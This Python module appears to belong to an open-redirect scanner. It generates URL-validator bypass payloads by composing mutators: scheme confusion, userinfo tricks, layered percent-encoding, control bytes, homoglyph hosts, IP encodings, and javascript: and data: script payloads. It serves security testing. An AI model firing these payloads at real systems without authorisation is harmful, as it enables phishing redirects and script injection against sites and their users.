"""Composable mutation grammar.

Payloads are generated from orthogonal mutators, not a flat wordlist. Each
mutator is a pure ``(ctx) -> list[str]`` targeting one specific parser
confusion; a composition layer then applies encoding/control transforms on top
of base payloads, which is where the long-tail bypasses live. A small registry
lets callers enable/disable mutator classes and lets contributors add mutators
without touching the core.
"""

from __future__ import annotations

from collections.abc import Callable, Iterable
from dataclasses import dataclass
from urllib.parse import quote

#: Placeholder attacker IP: RFC 5737 TEST-NET-1, reserved for documentation.
DEFAULT_CANARY_IP = "192.0.2.1"


@dataclass(frozen=True)
class MutationContext:
    """Inputs every mutator composes payloads from."""

    trusted_host: str
    canary_host: str
    trusted_scheme: str = "https"
    canary_ip: str = DEFAULT_CANARY_IP


Mutator = Callable[[MutationContext], list[str]]

_REGISTRY: dict[str, Mutator] = {}


def mutator(name: str) -> Callable[[Mutator], Mutator]:
    """Register a base mutator under *name* so the CLI/contributors can select it."""

    def decorator(fn: Mutator) -> Mutator:
        if name in _REGISTRY:
            raise ValueError(f"duplicate mutator name: {name}")
        _REGISTRY[name] = fn
        return fn

    return decorator


def registered_mutators() -> tuple[str, ...]:
    """Names of all registered base mutators, in registration order."""
    return tuple(_REGISTRY)


def get_mutator(name: str) -> Mutator:
    """Look up a registered mutator by name."""
    return _REGISTRY[name]


# --- base mutators ----------------------------------------------------------


@mutator("scheme_confusion")
def scheme_confusion(ctx: MutationContext) -> list[str]:
    """Slash/scheme confusion: parsers disagree on where the authority starts."""
    s, c = ctx.trusted_scheme, ctx.canary_host
    return [
        f"//{c}",
        f"{s}:/{c}",
        f"{s}:{c}",
        f"{s}:\\\\{c}",
        f"/\\{c}",
        f"\\/\\/{c}",
        f"///{c}",
    ]


@mutator("userinfo_abuse")
def userinfo_abuse(ctx: MutationContext) -> list[str]:
    """``@`` userinfo tricks: validator reads trusted as host, browser as credentials."""
    s, t, c = ctx.trusted_scheme, ctx.trusted_host, ctx.canary_host
    return [
        f"{s}://{t}@{c}",
        f"{s}://{t}%40{c}",
        f"{s}://{t}%2540{c}",
        f"{s}://{t}:password@{c}",
    ]


@mutator("host_affix")
def host_affix(ctx: MutationContext) -> list[str]:
    """Affix the trusted label to an attacker host, or hide it past a delimiter."""
    s, t, c = ctx.trusted_scheme, ctx.trusted_host, ctx.canary_host
    return [
        f"{s}://{t}.{c}",
        f"{s}://{c}/{t}",
        f"{s}://not{t}",
        f"{s}://{c}#{t}",
        f"{s}://{c}?{t}",
        f"{s}://{c}\\.{t}",
    ]


@mutator("encoding_layers")
def encoding_layers(ctx: MutationContext) -> list[str]:
    """Percent-encode separators once/twice/thrice; decode-N-times guards miss a layer."""
    s, t, c = ctx.trusted_scheme, ctx.trusted_host, ctx.canary_host
    return [
        f"{s}://{t}%40{c}",
        f"{s}://{t}%2540{c}",
        f"{s}://{t}%252540{c}",
        f"{s}:%2f%2f{c}",
        f"{s}:%2F%2f{c}",
        f"%2f%2f{c}",
    ]


@mutator("control_whitespace")
def control_whitespace(ctx: MutationContext) -> list[str]:
    """Inject control/space bytes the browser strips but a validator keeps."""
    s, t, c = ctx.trusted_scheme, ctx.trusted_host, ctx.canary_host
    out: list[str] = []
    for ch in ("%00", "%09", "%0a", "%0d", "%20"):
        out.append(f"{s}://{ch}{c}")
        out.append(f"{s}://{t}{ch}.{c}")
    return out


@mutator("idn_unicode")
def idn_unicode(ctx: MutationContext) -> list[str]:
    """IDN/homoglyph hosts: the browser maps Unicode dots/confusables to an attacker origin."""
    s, c = ctx.trusted_scheme, ctx.canary_host
    out = [
        f"{s}://{c.replace('.', chr(0x3002))}",
        f"{s}://{c.replace('.', chr(0xFF0E))}",
    ]
    if "e" in c:
        out.append(f"{s}://{c.replace('e', chr(0x0435), 1)}")
    return out


@mutator("ip_encodings")
def ip_encodings(ctx: MutationContext) -> list[str]:
    """Alternate IP-literal encodings a validator's string checks won't recognise."""
    s = ctx.trusted_scheme
    return [f"{s}://{form}" for form in _ip_forms(ctx.canary_ip)]


@mutator("path_traversal")
def path_traversal(ctx: MutationContext) -> list[str]:
    """Traversal/mixed-slash prefixes that resolve to a fresh authority in the browser."""
    c = ctx.canary_host
    return [
        f"/..//{c}",
        f"/.\\{c}",
        f"/%2e%2e//{c}",
    ]


@mutator("dangerous_scheme")
def dangerous_scheme(ctx: MutationContext) -> list[str]:
    """Content-executing schemes: an open redirect that escalates to script execution."""
    return [
        "javascript:alert(1)",
        "data:text/html,<script>alert(document.domain)</script>",
        "java\tscript:alert(1)",
        "vbscript:msgbox(1)",
    ]


# Keep the scanner's existing default set stable. Research-only mutators are
# registered below but are enabled only through an explicit versioned pack.
DEFAULT_MUTATORS: tuple[str, ...] = tuple(_REGISTRY)


@mutator("whatwg_ascii_control_strip")
def whatwg_ascii_control_strip(ctx: MutationContext) -> list[str]:
    """Raw ASCII tab/LF/CR parser differentials observed in browser URL parsing.

    WHATWG browsers remove these characters during URL preprocessing. Some
    application validators inspect the unmodified string. This family is
    experimental and excluded from the default mutator set until an endpoint
    demonstrates that its request/response path preserves the characters.
    """
    scheme = ctx.trusted_scheme
    trusted, canary = ctx.trusted_host, ctx.canary_host
    return [
        f"{scheme}://{trusted}\t@{canary}/",
        f"{scheme}://{trusted}\n@{canary}/",
        f"{scheme}://{trusted}\r@{canary}/",
    ]


@mutator("whatwg_relative_authority_strip")
def whatwg_relative_authority_strip(ctx: MutationContext) -> list[str]:
    """Relative-path forms whose embedded controls disappear in browser URL parsing.

    These model the relative redirect patterns documented in Jenkins
    CVE-2026-53437 and the CTFd open-redirect advisory. The caller's server
    framework must preserve the decoded controls into the Location value for
    the differential to be exploitable.
    """
    host = ctx.canary_host
    return [
        f"/\\t/\\t/{host}".replace("\\t", "\t"),
        f"//\\t/{host}".replace("\\t", "\t"),
        f"/\\n/\\n/{host}".replace("\\n", "\n"),
        f"//\\n/{host}".replace("\\n", "\n"),
    ]


EXPERIMENTAL_MUTATORS: tuple[str, ...] = (
    "whatwg_ascii_control_strip",
    "whatwg_relative_authority_strip",
)


def _ip_forms(ip: str) -> list[str]:
    """Decimal dword, per-octet octal and hex, hex dword, and IPv6-mapped forms."""
    octets = [int(p) for p in ip.split(".")]
    dword = (octets[0] << 24) | (octets[1] << 16) | (octets[2] << 8) | octets[3]
    return [
        str(dword),
        ".".join(f"0{o:o}" for o in octets),
        ".".join(f"0x{o:02x}" for o in octets),
        f"0x{dword:08x}",
        f"[::ffff:{ip}]",
    ]


# --- composition layer ------------------------------------------------------


def layer_encode(payload: str) -> list[str]:
    """Percent-encode structural chars in *payload* (mixed case + double-encode)."""
    out: list[str] = []
    for ch, enc in (("/", "%2f"), ("@", "%40"), (":", "%3a")):
        if ch in payload:
            out.append(payload.replace(ch, enc))
            out.append(payload.replace(ch, enc.upper()))
            out.append(payload.replace(ch, quote(enc)))  # double-encode (%2f -> %252f)
    return out


def layer_control(payload: str) -> list[str]:
    """Inject a control/space byte just after the ``//`` authority marker."""
    out: list[str] = []
    idx = payload.find("//")
    if idx != -1:
        pos = idx + 2
        for ch in ("%09", "%00", "%0d"):
            out.append(payload[:pos] + ch + payload[pos:])
    return out


LayerTransform = Callable[[str], list[str]]
LAYER_TRANSFORMS: tuple[LayerTransform, ...] = (layer_encode, layer_control)


def _flatten(lists: Iterable[list[str]]) -> list[str]:
    out: list[str] = []
    for item in lists:
        out.extend(item)
    return out


def _dedup(seq: Iterable[str]) -> list[str]:
    return list(dict.fromkeys(seq))


def compose(
    ctx: MutationContext,
    base_mutators: list[Mutator],
    depth: int = 2,
    max_candidates: int = 500,
    transforms: tuple[LayerTransform, ...] = LAYER_TRANSFORMS,
) -> list[str]:
    """Generate base payloads, then layer encoding/control transforms on top.

    ``depth`` 1 is base payloads only; each extra level applies every transform
    to the previous level's payloads. The combinatorial growth is bounded by
    *max_candidates*; output is deduplicated and order-stable.
    """
    base = _dedup(_flatten(m(ctx) for m in base_mutators))
    results = list(base)
    current = base
    for _ in range(max(0, depth - 1)):
        layered = _dedup(
            _flatten(t(payload) for payload in current for t in transforms)
        )
        results = _dedup(results + layered)
        current = layered
        if len(results) >= max_candidates:
            break
    return results[:max_candidates]


def generate(
    ctx: MutationContext,
    enabled: list[str] | None = None,
    depth: int = 2,
    max_candidates: int = 500,
) -> list[str]:
    """Generate a deduplicated candidate list from the enabled mutator classes."""
    names = list(DEFAULT_MUTATORS) if enabled is None else [n for n in enabled if n in _REGISTRY]
    base_mutators = [_REGISTRY[n] for n in names]
    return compose(ctx, base_mutators, depth=depth, max_candidates=max_candidates)
